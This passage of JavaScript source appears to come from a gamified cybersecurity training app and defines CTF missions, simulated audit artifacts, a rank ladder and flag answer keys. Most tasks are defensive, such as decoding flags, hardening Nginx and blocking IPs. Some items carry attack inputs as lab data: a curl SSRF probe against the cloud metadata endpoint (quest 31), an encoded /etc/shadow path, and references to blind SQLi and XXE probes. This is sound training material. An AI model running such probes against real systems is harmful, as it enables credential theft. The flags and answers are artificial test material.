      binwalk: ['0        0x0      RIFF WAVE audio', '128400   0x1F590  LIST/INFO chunk comment: "FS{WAV_SPECTRO_18K}"'],
      lsb: 'Inspect LIST/INFO chunk via "binwalk radar_audio.wav" or decode 18kHz Morse from "exiftool radar_audio.wav"!'
    }
  },
  /* --- Virtual Mobile & Hardware Artifacts (`apk-inspect`, `plist-inspect`, `firmware-inspect`) --- */
  mobileHw: {
    'fintech_lab.apk': [
      '=== [APK STATIC MANIFEST & SMALI AUDIT :: fintech_lab.apk] ===',
      'Package         : dev.futuristicsoftwares.fintechlab',
      'android:debuggable="true"   [HIGH — Disable in release builds!]',
      'android:allowBackup="true"  [MEDIUM — Allows adb backup extraction!]',
      '<activity android:name=".InternalVaultWebView" android:exported="true" />  [CRITICAL — Missing permission guard!]',
      'res/values/strings.xml -> api_pin_hash_b64 = "' + b64('FS{APK_EXPORTED_FALSE}') + '"',
      'REMEDIATION     : patch android exported=false'
    ],
    'ios_wallet.plist': [
      '=== [iOS Info.plist & Keychain Security Audit :: ios_wallet.plist] ===',
      '<key>NSAllowsArbitraryLoads</key><true/>   [CRITICAL — Disables App Transport Security HTTPS enforcement!]',
      '<key>kSecAttrAccessible</key><string>kSecAttrAccessibleAlways</string>  [HIGH — Use WhenUnlockedThisDeviceOnly!]',
      '<key>LabAuditToken</key><string>' + caesar('FS{IOS_ATS_STRICT}', 13) + '</string>  (ROT13 encoded!)'
    ],
    'router_fw_v2.bin': [
      '=== [HARDWARE FIRMWARE BINWALK & UART AUDIT :: router_fw_v2.bin] ===',
      '0x000000  u-boot bootloader header (MIPS32 big-endian)',
      '0x040000  Squashfs filesystem, little endian, rootfs extracted',
      '0x120800  /etc/shadow.fw -> root:$1$legacy_md5_hardcoded_hash',
      '0x140020  UART_CONSOLE: baud=115200 root_shell=NO_AUTH  [CRITICAL — Disable UART root shell & lock JTAG/SWD fuses!]',
      `0x140100  NV_RAM_KEY (Hex): ${hex('FS{UART_115200_LOCK}')}`
    ],
    'smartlock_ble.gatt': [
      '=== [IoT BLUETOOTH LOW ENERGY (BLE) GATT AUDIT :: smartlock_ble.gatt] ===',
      'Service UUID : 0xFF10 (Door Control Service)',
      'Char 0xFF11  : UNLOCK_CMD | Properties: WRITE_WITHOUT_RESPONSE | Auth: NONE (Unauthenticated Replay!)',
      'Char 0xFF12  : DEVICE_DIAG | Read Value (Base32): ' + b32('FS{BLE_GATT_AUTH}'),
      'REMEDIATION  : Require LE Secure Connections bonding + challenge-response nonce + AES-CCM!'
    ]
  }
};

/* ==================== 10-RANK CAREER LADDER (300 MISSIONS | 82,800 XP) ==================== */
const RANKS = [
  { rank: 0, title: 'RANK 0 // SECURITY TRAINEE', minSolved: 0, minXp: 0, reqEasy: 0, reqNormal: 0, reqHard: 0, reqElite: 0, unlock: 'PHASE 1: EASY Tier (75 hands-on tasks incl. Anti-Scam & Beginner Path) + 67 Crypto/Codec Tools + Virtual Linux Lab' },
  { rank: 1, title: 'RANK 1 // TIER-1 SOC ANALYST', minSolved: 30, minXp: 3000, reqEasy: 30, reqNormal: 0, reqHard: 0, reqElite: 0, unlock: 'SOC Analyst Badge + Full Sandbox Evidence Vault + Lab VPN Tunnel Ready' },
  { rank: 2, title: 'RANK 2 // CYBER FOUNDATIONS SPECIALIST', minSolved: 75, minXp: 7500, reqEasy: 75, reqNormal: 0, reqHard: 0, reqElite: 0, unlock: 'PHASE 2 UNLOCKED: NORMAL/MEDIUM Tier (87 tasks) + 12 VPN Cyber-Range VMs + National Portal Defense' },
  { rank: 3, title: 'RANK 3 // NETWORK & WEB DEFENDER (MIRAGE)', minSolved: 118, minXp: 16100, reqEasy: 75, reqNormal: 43, reqHard: 0, reqElite: 0, unlock: 'SECTOR MIRAGE (V-Display, VPN/WG Lab Hub, CyberRange Lab v1.0, CyberBrowser v4.0, World Preview)' },
  { rank: 4, title: 'RANK 4 // BLUE-TEAM SECURITY ENGINEER', minSolved: 162, minXp: 24900, reqEasy: 75, reqNormal: 87, reqHard: 0, reqElite: 0, unlock: 'PHASE 3 UNLOCKED: HARD Tier (74 tasks) + Ransomware Defense, CloudTrail, Reversing, Binary Defense & Mobile/HW' },
  { rank: 5, title: 'RANK 5 // DFIR INCIDENT RESPONDER', minSolved: 199, minXp: 37850, reqEasy: 75, reqNormal: 87, reqHard: 37, reqElite: 0, unlock: 'DFIR Forensics, Ransomware Containment & Cloud Hardening Seal' },
  { rank: 6, title: 'RANK 6 // SENIOR THREAT HUNTER', minSolved: 236, minXp: 50800, reqEasy: 75, reqNormal: 87, reqHard: 74, reqElite: 0, unlock: 'PHASE 4 UNLOCKED: ELITE Tier (64 Sovereign Defense & Apex Boss tasks across all 9 Categories)' },
  { rank: 7, title: 'RANK 7 // ADVERSARY DEFENSE SPECIALIST', minSolved: 257, minXp: 61300, reqEasy: 75, reqNormal: 87, reqHard: 74, reqElite: 21, unlock: 'National Cyber-Defense & Adversary Containment Seal' },
  { rank: 8, title: 'RANK 8 // PRINCIPAL SECURITY ARCHITECT', minSolved: 279, minXp: 72300, reqEasy: 75, reqNormal: 87, reqHard: 74, reqElite: 43, unlock: 'Zero-Trust Sovereign Infrastructure Architect Seal' },
  { rank: 9, title: 'RANK 9 // CISO GRANDMASTER WHITE-HAT', minSolved: 300, minXp: 82800, reqEasy: 75, reqNormal: 87, reqHard: 74, reqElite: 64, unlock: 'ALL 300/300 CONQUERED — FULL UNRESTRICTED WORLD CYBER-INTEL UNLOCKED!' }
];

const TIER_META = {
  easy:   { label: 'EASY',   xp: 100, reqRank: 0, range: '75 Tasks' },
  normal: { label: 'NORMAL', xp: 200, reqRank: 2, range: '87 Tasks' },
  hard:   { label: 'HARD',   xp: 350, reqRank: 4, range: '74 Tasks' },
  elite:  { label: 'ELITE',  xp: 500, reqRank: 6, range: '64 Tasks' }
};

const FEEL_BY_TIER = {
  easy:   ['Warmup', 'Field Ready'],
  normal: ['Tactical', 'Solid Logic'],
  hard:   ['Challenging', 'Hardcore'],
  elite:  ['Brutal', 'Apex Boss']
};

/**
 * Helper to create an un-Googleable hands-on mission.
 * extra = { category, missionType ('live-action'|'lab-ctf'), actionPatterns: [regexStr...], actionExample, difficultyFeel }
 */
function makeQuest(num, tier, domain, title, prompt, answers, hint, toolHint, lesson, extra = {}) {
  const meta = TIER_META[tier];
  const category = extra.category || inferCategory(domain, toolHint);
  const missionType = extra.missionType || (extra.actionPatterns && extra.actionPatterns.length ? 'live-action' : 'lab-ctf');
  const feelList = FEEL_BY_TIER[tier] || ['Tactical'];
  const difficultyFeel = extra.difficultyFeel || feelList[num % feelList.length];
  return {
    num,
    id: `CTF-${String(num).padStart(3, '0')}`,
    tier,
    tierLabel: meta.label,
    xp: meta.xp,
    reqRank: meta.reqRank,
    category,
    domain,
    missionType,
    difficultyFeel,
    title,
    prompt,
    answers: answers.map((a) => String(a).toLowerCase().trim()),
    actionPatterns: Array.isArray(extra.actionPatterns) ? extra.actionPatterns : [],
    actionExample: extra.actionExample || '',
    hint,
    toolHint,
    lesson
  };
}

function inferCategory(domain, toolHint) {
  const d = `${domain} ${toolHint}`.toLowerCase();
  if (d.includes('stego') || d.includes('exif') || d.includes('binwalk')) return 'Stego';
  if (d.includes('revers') || d.includes('objdump') || d.includes('decompile')) return 'Reversing';
  if (d.includes('pwn') || d.includes('binary') || d.includes('checksec') || d.includes('gdb')) return 'Pwn';
  if (d.includes('mobile') || d.includes('hardware') || d.includes('apk') || d.includes('firmware') || d.includes('iot')) return 'Mobile & Hardware';
  if (d.includes('osint') || d.includes('whois') || d.includes('tls-cert') || d.includes('git-log')) return 'OSINT';
  if (d.includes('crypto') || d.includes('codec') || d.includes('xor') || d.includes('vigenere') || d.includes('hmac') || d.includes('b64') || d.includes('b32') || d.includes('rot') || d.includes('morse')) return 'Crypto';
  if (d.includes('web') || d.includes('bounty') || d.includes('owasp') || d.includes('curl') || d.includes('dirb') || d.includes('webserver')) return 'Web';
  if (d.includes('dfir') || d.includes('forens') || d.includes('pcap') || d.includes('edr') || d.includes('mitre') || d.includes('log') || d.includes('ad') || d.includes('windows')) return 'Forensics';
  return 'Misc';
}

/* ==================== ALL 250 UN-GOOGLEABLE HANDS-ON MISSIONS ==================== */
const QUESTS = [
  /* ==================== TIER 1: EASY (001 - 025) — +100 XP ==================== */
  makeQuest(1, 'easy', 'SOC & Crypto', 'Intercepted Base64 Auth Header',
    `[CRYPTO LAB] SOC Alert captured suspicious header "X-Trace-Token: ${b64('FS{SIGNAL_BREACH}')}". Decode it offline with "b64dec" (or open "codec") and submit the exact FS{...} flag.`,
    ['fs{signal_breach}', 'signal_breach'],
    'Run: b64dec RlN7U0lHTkFMX0JSRUFDSH0=  then submit: flag FS{SIGNAL_BREACH}', 'b64dec',
    'Base64 is encoding, never encryption — decode intercepted tokens offline without leaking data to external sites.',
    { category: 'Crypto' }),

  makeQuest(2, 'easy', 'SOC & Crypto', 'Hex-Encoded C2 Beacon Tag',
    `[CRYPTO LAB] Firewall log captured hex payload: "${hex('FS{ZERO_TRUST_02}')}". Convert the hexadecimal bytes to ASCII text using "hex2txt" and submit the flag.`,
    ['fs{zero_trust_02}', 'zero_trust_02'],
    'Run: hex2txt <hex>  then submit: flag <decoded>', 'hex2txt',
    'Attackers hex-encode short beacon markers to evade naive ASCII string rules.',
    { category: 'Crypto' }),

  makeQuest(3, 'easy', 'Web & Forensics', 'Nginx Access Log Percent-Decode Hunt',
    `[WEB FORENSICS] Inspect "/var/log/nginx/access.log" using "cat /var/log/nginx/access.log" — find the percent-encoded path on line 1 ("${urlEnc('etc/shadow')}") and decode it via "urldec"!`,
    ['etc/shadow', '/etc/shadow'],
    'Run: cat /var/log/nginx/access.log -> urldec %65%74%63%2F%73%68%61%64%6F%77', 'cat',
    'Normalize URL percent-encoding before matching web logs against intrusion detection rules.',
    { category: 'Web' }),

  makeQuest(4, 'easy', 'SOC & Crypto', 'ROT13 Phishing Dropper Note',
    `[CRYPTO LAB] Analyst recovered obfuscated script note: "${caesar('FS{DEFEND_LINUX_04}', 13)}". Decode this ROT13 payload offline via "rot13".`,
    ['fs{defend_linux_04}', 'defend_linux_04'],
    'Run: rot13 <ciphertext>', 'rot13',
    'ROT13 shifts each Latin letter by 13 places; applying it twice restores the original plaintext.',
    { category: 'Crypto' }),

  makeQuest(5, 'easy', 'Network Recon', 'Live Stealth SSH Port Discovery',
    '[LIVE RECON] An operator moved OpenSSH off its default port on workstation-01 & lab-vault-01. Run "ss -tulnp" (or "cat /etc/ssh/sshd_config") to discover the REAL stealth SSH listening port and its FS{...} audit token!',
    ['fs{socket_ssh_2294}', 'fs{sshd_port_2294}', '2294'],
    'Run: ss -tulnp  OR  cat /etc/ssh/sshd_config to find the hidden port & FS{...} flag!', 'ss',
    'Checking live listening sockets ("ss -tulnp") reveals real service ports instead of guessing defaults.',
    { category: 'Forensics' }),

  makeQuest(6, 'easy', 'VPN & Network', 'WireGuard Config Audit Extraction',
    '[LIVE CONFIG AUDIT] Inspect "/etc/wireguard/wg0.conf" with "cat /etc/wireguard/wg0.conf" to audit the Cyber-Range peer endpoint and capture the hidden # AUDIT_FLAG=... embedded inside.',
    ['fs{wg_split_51820}'],
    'Run: cat /etc/wireguard/wg0.conf and read the # AUDIT_FLAG line.', 'cat',
    'Always audit WireGuard configs for strict split-tunnel AllowedIPs and private tunnel DNS.',
    { category: 'Misc' }),

  makeQuest(7, 'easy', 'Web Hardening', 'Live HTTP Header Audit & HSTS Patch',
    '[⚡ LIVE ACTION] Probe "curl -i http://10.10.14.11/" to inspect its response headers — Strict-Transport-Security is MISSING! Harden Nginx LIVE right now by running "patch nginx hsts=on" (auto-captures flag!).',
    ['fs{patch_nginx_hsts}', 'hsts'],
    'Step 1: curl -i http://10.10.14.11/  |  Step 2: Execute live command: patch nginx hsts=on', 'patch',
    'Enforcing HSTS (Strict-Transport-Security) stops SSL-stripping downgrade attacks at the browser level.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+nginx\\s+hsts(=on)?$'], actionExample: 'patch nginx hsts=on' }),

  makeQuest(8, 'easy', 'Web Hardening', 'Live Content-Security-Policy Hardening',
    '[⚡ LIVE ACTION] Audit "/etc/nginx/nginx.conf" via "cat /etc/nginx/nginx.conf" — XSS protection header CSP is missing! Deploy strict CSP LIVE using "patch nginx csp=strict" (no "flag" command needed!).',
    ['fs{patch_nginx_csp}', 'csp'],
    'Step 1: cat /etc/nginx/nginx.conf  |  Step 2: Execute live command: patch nginx csp=strict', 'patch',
    'A strict Content-Security-Policy without unsafe-inline blocks injected XSS scripts automatically.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+nginx\\s+csp(=strict|=on)?$'], actionExample: 'patch nginx csp=strict' }),

  makeQuest(9, 'easy', 'Linux Hardening', 'Live Private SSH Key Permission Lock',
    '[⚡ LIVE ACTION] OpenSSH rejected your analyst key because permissions are too open! Run "ls -la ~/.ssh" to see the exposed file, then lock it down LIVE with "chmod <mode> ~/.ssh/id_ed25519" so ONLY owner has rw-------!',
    ['fs{ssh_key_locked_600}'],
    'Step 1: ls -la ~/.ssh  |  Step 2: Run live command: chmod 600 ~/.ssh/id_ed25519', 'chmod',
    'Running chmod 600 ~/.ssh/id_ed25519 prevents any other local user from reading your private SSH key.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^chmod\\s+0?600\\s+(~|\\$home|/home/analyst)?/?\\.ssh/id_ed25519$'], actionExample: 'chmod 600 ~/.ssh/id_ed25519' }),

  makeQuest(10, 'easy', 'Linux Hardening', 'Live World-Writable Deploy Script Lock',
    '[⚡ LIVE ACTION] Audit "/home/analyst" with "ls -la ~" — notice "deploy.sh" is mode 0777 (world-writable!). Lock it down LIVE to rwxr-xr-x using "chmod <mode> ~/deploy.sh"!',
    ['fs{deploy_script_755}'],
    'Step 1: ls -la ~  |  Step 2: Run live command: chmod 755 ~/deploy.sh', 'chmod',
    'World-writable scripts (0777) enable instant local privilege escalation — lock executables to 0755.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^chmod\\s+0?755\\s+(~|\\$home|/home/analyst)?/?deploy\\.sh$'], actionExample: 'chmod 755 ~/deploy.sh' }),

  makeQuest(11, 'easy', 'SOC & Crypto', 'Binary Telemetry Stream Recovery',
    `[CRYPTO LAB] Sensor dump emitted 8-bit ASCII binary: "${toBin('FS{BIN_SOC24}')}". Convert this binary stream to text offline using "bin2txt".`,
    ['fs{bin_soc24}', 'bin_soc24'],
    'Run: bin2txt <bits>', 'bin2txt',
    'Binary dumps appear in raw protocol captures and embedded firmware diagnostics.',
    { category: 'Crypto' }),

  makeQuest(12, 'easy', 'SOC & Crypto', 'Atbash Mirror Cipher Recovery',
    `[CRYPTO LAB] Incident note uses A<->Z mirror substitution: "${atbash('FS{ATBASH_WALL}')}". Decrypt the Atbash cipher using "atbash".`,
    ['fs{atbash_wall}', 'atbash_wall'],
    'Run: atbash <ciphertext>', 'atbash',
    'Recognizing classical monoalphabetic substitutions accelerates rapid obfuscation triage.',
    { category: 'Crypto' }),

  makeQuest(13, 'easy', 'Forensics & PCAP', 'Live DNS Exfiltration PCAP Reconstruction',
    '[FORENSICS LAB] Inspect the captured packet stream using "pcap dns_exfil.pcap"! Reassemble the 3 leftmost hex DNS labels (01 + 02 + 03) and decode them with "hex2txt" to capture the covert flag!',
    ['fs{dns_tunnel_53}'],
    'Step 1: pcap dns_exfil.pcap  |  Step 2: hex2txt 46537b444e535f54554e4e454c5f35337d', 'pcap',
    'Blocking direct outbound UDP/53 and monitoring high-entropy DNS labels stops covert DNS tunneling.',
    { category: 'Forensics' }),

  makeQuest(14, 'easy', 'Forensics & PCAP', 'Live TLS 1.3 & JA4 Downgrade PCAP Hunt',
    '[FORENSICS LAB] Inspect "pcap tls_c2.pcap" to catch a legacy TLS downgrade cipher alongside PQC handshakes — submit the exact FS{...} flag captured in the trace!',
    ['fs{tls13_pqc_ja4}'],
    'Run: pcap tls_c2.pcap and read the FLAG field.', 'pcap',
    'Enforcing TLS 1.3 + inspecting JA4 fingerprints exposes legacy RC4/CBC downgrade anomalies.',
    { category: 'Forensics' }),

  makeQuest(15, 'easy', 'Web Hardening', 'Live Anti-Clickjacking Framing Patch',
    '[⚡ LIVE ACTION] Run "curl -i http://10.10.14.11/" — X-Frame-Options is missing, leaving login open to clickjacking! Harden Nginx LIVE via "patch nginx xfo=deny"!',
    ['fs{patch_nginx_xfo}'],
    'Execute live command: patch nginx xfo=deny', 'patch',
    'Setting X-Frame-Options: DENY and CSP frame-ancestors \'none\' kills invisible iframe clickjacking.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+nginx\\s+(xfo(=deny)?|frame-ancestors)$'], actionExample: 'patch nginx xfo=deny' }),

  makeQuest(16, 'easy', 'OSINT & DNS', 'Live Passive DNS SPF Record Hunt',
    '[OSINT LAB] Query the virtual domain "mirage.fs.local" using "dig mirage.fs.local" (or "cat /lab/evidence/dns_zone.txt") to verify its authorized mail sender SPF TXT record and extract its FS{...} flag!',
    ['fs{osint_spf_42}', 'fs{spf_rec_42}'],
    'Run: dig mirage.fs.local  and read the SPF TXT line.', 'dig',
    'Inspecting SPF TXT records reveals authorized mail relays and spoofing gaps during domain OSINT.',
    { category: 'OSINT' }),

  makeQuest(17, 'easy', 'OSINT & DNS', 'Live DKIM Ed25519 Selector Inspection',
    '[OSINT LAB] Run "dig mirage.fs.local" and inspect the "selector1._domainkey" TXT record to verify cryptographic email signing and capture the FS{...} flag!',
    ['fs{osint_dkim_ed}', 'fs{dkim_ed25519}'],
    'Run: dig mirage.fs.local  and inspect the DKIM TXT entry.', 'dig',
    'DKIM cryptographically binds headers and message bodies to the sending domain\'s DNS public key.',
    { category: 'OSINT' }),

  makeQuest(18, 'easy', 'OSINT & DNS', 'Live DMARC Reject Policy Verification',
    '[OSINT LAB] Query "dig mirage.fs.local" and inspect "_dmarc.mirage.fs.local" to verify spoof-rejection enforcement and extract its FS{...} flag!',
    ['fs{osint_dmarc_rej}', 'fs{dmarc_reject}'],
    'Run: dig mirage.fs.local  and inspect the _dmarc TXT record.', 'dig',
    'Publishing v=DMARC1; p=reject; prevents threat actors from spoofing your brand email domain.',
    { category: 'OSINT' }),

  makeQuest(19, 'easy', 'SOC & Crypto', 'Live SHA-256 Artifact Verification',
    '[CRYPTO LAB] Compute the cryptographic digest of the evidence string "fs-chain-2027" using built-in "hash fs-chain-2027" and submit the first 10 lowercase hex characters!',
    ['__HASH_Q19__'],
    'Run: hash fs-chain-2027  and submit the first 10 hex characters of SHA-256.', 'hash',
    'SHA-256 produces a deterministic 64-hex-character (256-bit) fingerprint for forensic evidence integrity.',
    { category: 'Crypto' }),

  makeQuest(20, 'easy', 'SOC & Crypto', 'Reversed Malware C2 Domain Recovery',
    `[CRYPTO LAB] Suspicious dropper hides a staging host backwards: "${rev('fs{rev_dropper_20}')}". Reverse it offline with "rev" to extract the flag!`,
    ['fs{rev_dropper_20}'],
    'Run: rev <string>', 'rev',
    'String reversal is widely used in shell and PowerShell scripts to dodge static grep IOC scans.',
    { category: 'Crypto' }),

  makeQuest(21, 'easy', 'Forensics & Incident Response', 'Live Rogue Beacon Process Termination',
    '[⚡ LIVE ACTION] Run "ps aux" right now to hunt an active cryptominer/C2 beacon burning 89% CPU on workstation-01! Terminate the malicious PID LIVE with "kill -9 <pid>"!',
    ['fs{beacon_pid_4821}'],
    'Step 1: ps aux  (spot PID 4821 .xmr_beacon)  |  Step 2: kill -9 4821', 'kill',
    'Hunting live process trees ("ps aux") and terminating active implants stops ongoing C2 exfiltration immediately.',
    { category: 'Forensics', missionType: 'live-action', actionPatterns: ['^kill\\s+(-9\\s+)?4821$'], actionExample: 'kill -9 4821' }),

  makeQuest(22, 'easy', 'Forensics & Firewall', 'Live Attacker IP Firewall Block (auth.log)',
    '[⚡ LIVE ACTION] Hunt the brute-force attacker IP inside "/var/log/auth.log" using "grep Failed /var/log/auth.log", then BLOCK that exact attacker IP LIVE using "ufw deny from <ip>" (or "nft drop <ip>")!',
    ['fs{auth_brute_185}'],
    'Step 1: grep Failed /var/log/auth.log  |  Step 2: ufw deny from 185.220.101.45', 'ufw',
    'Correlating auth.log brute-force bursts directly into UFW/nftables drop rules halts active credential stuffing.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^(ufw\\s+deny\\s+(from\\s+)?|nft\\s+drop\\s+|block-ip\\s+|iptables\\s+.*-s\\s+)185\\.220\\.101\\.45\\b'], actionExample: 'ufw deny from 185.220.101.45' }),

  makeQuest(23, 'easy', 'Web Hardening', 'Live Session Cookie HttpOnly Lock',
    '[⚡ LIVE ACTION] Inspect "curl -i http://10.10.14.11/" — the Set-Cookie header for "fs_sess" is missing HttpOnly! Lock cookies LIVE by executing "patch cookie httponly"!',
    ['fs{patch_cookie_httponly}'],
    'Step 1: curl -i http://10.10.14.11/  |  Step 2: patch cookie httponly', 'patch',
    'HttpOnly blocks document.cookie JavaScript reads so XSS bugs cannot steal session tokens.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+cookie\\s+httponly$'], actionExample: 'patch cookie httponly' }),

  makeQuest(24, 'easy', 'SOC & Crypto', 'Caesar Shift +5 Log Recovery',
    `[CRYPTO LAB] SOC intercepted shifted alert tag: "${caesar('FS{BLUE_TEAM_24}', 5)}". Shift backwards by 5 using "caesar -5" (or "caesar-brute") to capture the flag.`,
    ['fs{blue_team_24}'],
    'Run: caesar -5 <text>', 'caesar',
    'Testing all 25 rotations cracks monoalphabetic Caesar shifts in milliseconds.',
    { category: 'Crypto' }),

  makeQuest(25, 'easy', 'DFIR & Forensics', 'Chained Virtual Artifact Unwrap (signal_01.hex)',
    '[FORENSICS LAB] Inspect "/lab/evidence/signal_01.hex" using "cat signal_01.hex", unwrap Hex -> Base64 using "hex2txt" then "b64dec", and capture the flag!',
    ['fs{signal_breach}', 'signal_breach'],
    'Chain: cat signal_01.hex -> hex2txt <hex> -> b64dec <b64>', 'cat',
    'Chained Hex + Base64 encoding is a real-world log & loader obfuscation pattern.',
    { category: 'Forensics' }),

  /* ==================== TIER 2: NORMAL (026 - 055) — +200 XP ==================== */
  makeQuest(26, 'normal', 'Network Forensics', 'CIDR Broadcast Ceiling Hunt (/26)',
    '[NETWORK LAB] Inspect "cat waf_alert.log" to find CONTAINED_SUBNET, then run "cidr <subnet>" to compute its exact IPv4 broadcast address!',
    ['192.168.40.127'],
    'Run: cat waf_alert.log -> cidr 192.168.40.64/26', 'cidr',
    'Accurate CIDR boundary calculation prevents accidentally blocking neighboring production ranges.',
    { category: 'Misc' }),

  makeQuest(27, 'normal', 'Network Forensics', 'DMZ Subnet Usable Host Count (/28)',
    '[NETWORK LAB] Architect provisioned DMZ segment 10.20.30.16/28. Run "cidr 10.20.30.16/28" and submit the exact count of usable host IPs!',
    ['14', '14 hosts'],
    'Run: cidr 10.20.30.16/28 and check Usable Hosts.', 'cidr',
    'A /28 provides 16 total addresses minus network & broadcast = 14 usable hosts.',
    { category: 'Misc' }),

  makeQuest(28, 'normal', 'Network Forensics', 'VLAN Network Base Isolation (/25)',
    '[NETWORK LAB] Intrusion alert cites host 172.16.88.200 inside a /25 VLAN. Run "cidr 172.16.88.200/25" and submit the exact network base IP to isolate that VLAN!',
    ['172.16.88.128'],
    'Run: cidr 172.16.88.200/25 and read Network.', 'cidr',
    'Identifying the exact /25 half lets responders quarantine one VLAN cleanly.',
    { category: 'Misc' }),

  makeQuest(29, 'normal', 'SOC & Crypto', 'Chained Hex -> Base64 Payload Unwrap',
    `[CRYPTO LAB] Proxy log captured double-wrapped beacon: "${hex(b64('FS{CHAIN_CLEAR_29}'))}". Unwrap Hex first, then Base64 (or use "autodecode")!`,
    ['fs{chain_clear_29}'],
    'Chain: hex2txt <payload> -> b64dec <result>  (or autodecode <payload>)', 'hex2txt',
    'Multi-stage decoders are daily tools for SOC analysts triaging obfuscated HTTP beacons.',
    { category: 'Crypto' }),

  makeQuest(30, 'normal', 'SOC & Crypto', 'Chained URL -> Base64 OAuth Param',
    `[CRYPTO LAB] Captured query parameter: "${urlEnc(b64('FS{PACKET_GUARD_30}'))}". Chain "urldec" then "b64dec" to capture the flag!`,
    ['fs{packet_guard_30}'],
    'Chain: urldec <val> -> b64dec <val>', 'urldec',
    'Always unwrap transport encoding (URL) before payload encoding (Base64).',
    { category: 'Crypto' }),

  makeQuest(31, 'normal', 'Web & Cloud Lab', 'Live SSRF Cloud Metadata Probe (10.10.30.33)',
    '[WEB LAB] Probe the vulnerable fetcher at "curl -i http://10.10.30.33/fetch?url=http://169.254.169.254/latest/meta-data/" (or inspect /var/log/nginx/access.log) and capture the exposed IMDSv1 AuditFlag!',
    ['fs{ssrf_imdsv1_block}', 'fs{ssrf_imds_31}'],
    'Run: curl -i http://10.10.30.33/fetch?url=http://169.254.169.254/latest/meta-data/', 'curl',
    'Blocking 169.254.0.0/16 & enforcing IMDSv2 stops SSRF metadata credential theft.',
    { category: 'Web' }),

  makeQuest(32, 'normal', 'Web Hardening', 'Live CORS Reflected Origin Audit & Fix',
    '[⚡ LIVE ACTION] Probe "curl -i http://10.10.50.90/api/me" — it reflects untrusted Origin with Allow-Credentials: true! Seal CORS LIVE with "patch cors allowlist"!',
    ['fs{cors_reflect_creds}', 'fs{patch_cors_allowlist}'],
    'Step 1: curl -i http://10.10.50.90/api/me  |  Step 2: patch cors allowlist', 'patch',
    'Never reflect arbitrary Origin headers alongside Access-Control-Allow-Credentials: true.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+cors\\s+allowlist$'], actionExample: 'patch cors allowlist' }),

  makeQuest(33, 'normal', 'Web & Crypto', 'Intercepted JWT Claim Extraction',
    `[CRYPTO/WEB LAB] Inspect this intercepted JWT using "jwtdec": "${b64url({ alg: 'HS256', typ: 'JWT' })}.${b64url({ sub: 'analyst', scope: 'audit', flag: 'FS{JWT_VERIFIED_33}' })}.sig". Submit the exact flag claim!`,
    ['fs{jwt_verified_33}'],
    'Run: jwtdec <token>', 'jwtdec',
    'JWT payloads are only Base64URL encoded — never store secrets inside JWT claims.',
    { category: 'Web' }),

  makeQuest(34, 'normal', 'Web Hardening', 'Live JWT Algorithm Pinning Fix',
    '[⚡ LIVE ACTION] Audit "/opt/app/jwt_verify.js" via "cat /opt/app/jwt_verify.js" — it trusts dynamic hdr.alg (allowing alg:none & HS256 downgrade!). Patch it LIVE with "patch jwt pin=RS256"!',
    ['fs{patch_jwt_rs256}'],
    'Step 1: cat /opt/app/jwt_verify.js  |  Step 2: patch jwt pin=RS256', 'patch',
    'Always pin an explicit verification algorithm allowlist server-side instead of trusting token headers.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+jwt\\s+pin=(rs256|eddsa)$'], actionExample: 'patch jwt pin=RS256' }),

  makeQuest(35, 'normal', 'Web & Forensics', 'Access Log IDOR Ownership Bypass Hunt',
    '[WEB FORENSICS] Grep "/var/log/nginx/access.log" for "invoices" ("grep invoices /var/log/nginx/access.log") to catch tenant 1042 accessing invoice 1043 and capture the FS{...} incident tag!',
    ['fs{idor_inv_1043}'],
    'Run: grep invoices /var/log/nginx/access.log', 'grep',
    'Enforce server-side object ownership checks (WHERE id=? AND owner=session.uid) on every record.',
    { category: 'Web' }),

  makeQuest(36, 'normal', 'Web & Forensics', 'Blind SQLi Latency Anomaly Hunt',
    '[WEB FORENSICS] Search "/var/log/nginx/access.log" for "SLEEP" ("grep SLEEP /var/log/nginx/access.log") to catch a 5-second blind SQLi latency spike and capture its FS{...} tag!',
    ['fs{blind_sqli_5018}'],
    'Run: grep SLEEP /var/log/nginx/access.log', 'grep',
    'Parameterized prepared statements separate SQL syntax from user inputs permanently.',
    { category: 'Web' }),

  makeQuest(37, 'normal', 'Web Hardening', 'Live SameSite Anti-CSRF Cookie Hardening',
    '[⚡ LIVE ACTION] Review "curl -i http://10.10.14.11/" — fs_sess lacks SameSite protection against cross-site POST forgery. Enforce SameSite LIVE via "patch cookie samesite=strict"!',
    ['fs{patch_cookie_samesite}'],
    'Execute live command: patch cookie samesite=strict', 'patch',
    'Combine SameSite=Strict/Lax cookies with per-session synchronizer tokens on state-changing routes.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+cookie\\s+samesite=(strict|lax)$'], actionExample: 'patch cookie samesite=strict' }),

  makeQuest(38, 'normal', 'Web & Forensics', 'WAF XML External Entity Probe Hunt',
    '[WEB FORENSICS] Search "/var/log/waf.log" for "ENTITY" ("grep ENTITY /var/log/waf.log") to inspect the blocked XXE DTD probe and capture its FS{...} tag!',
    ['fs{xxe_dtd_blocked}'],
    'Run: grep ENTITY /var/log/waf.log', 'grep',
    'Disable DTD/DOCTYPE and external entity resolution in every XML parser.',
    { category: 'Web' }),

  makeQuest(39, 'normal', 'Network Forensics', 'Live Xmas Scan PCAP Forensics',
    '[FORENSICS LAB] Inspect "pcap syn_xmas.pcap" to locate the anomalous [FPU] (FIN+PSH+URG) stealth probe and capture its FS{...} flag!',
    ['fs{pcap_xmas_fpu}'],
    'Run: pcap syn_xmas.pcap and read the [FPU] packet line.', 'pcap',
    'Stateful firewalls drop malformed TCP flag combinations like FIN+PSH+URG at the perimeter.',
    { category: 'Forensics' }),

  makeQuest(40, 'normal', 'Network Forensics', 'Live RDP SYN Burst PCAP Hunt',
    '[FORENSICS LAB] Inside "pcap syn_xmas.pcap", inspect the half-open TCP SYN probe targeting port 3389 and capture its FS{...} flag!',
    ['fs{pcap_syn_3389}'],
    'Run: pcap syn_xmas.pcap and read the port 3389 probe line.', 'pcap',
    'Enabling tcp_syncookies=1 and placing RDP behind WireGuard neutralizes internet SYN scanning.',
    { category: 'Forensics' }),

